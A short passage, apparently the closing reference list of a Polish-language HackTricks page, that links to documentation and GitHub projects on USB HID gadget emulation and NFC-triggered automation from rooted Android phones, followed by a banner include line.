- [19] [Dokumentacja Kali Linux — USB-Arsenal w NetHunter](https://www.kali.org/docs/nethunter/nethunter-usbarsenal/)
- [20] [Dokumentacja jądra Linux — sterownik gadżetu USB HID](https://docs.kernel.org/usb/gadget_hid.html)
- [21] [Narzędzie USB Gadget](https://github.com/tejado/android-usb-gadget)
- [22] [NFC do HID](https://github.com/androidmalware/NFC-to-HID)
- [23] [NfcScreenOff](https://github.com/Jon8RFC/NfcScreenOff)
- [24] [Zmień zrootowany telefon z Androidem w uwierzytelniacz NFC i narzędzie automatyzacji dla komputera](https://mobile-hacker.com/2026/09/21/turn-a-rooted-android-phone-into-an-nfc-authenticator-and-automation-tool-for-your-pc/)

{{#include ../banners/hacktricks-training.md}}
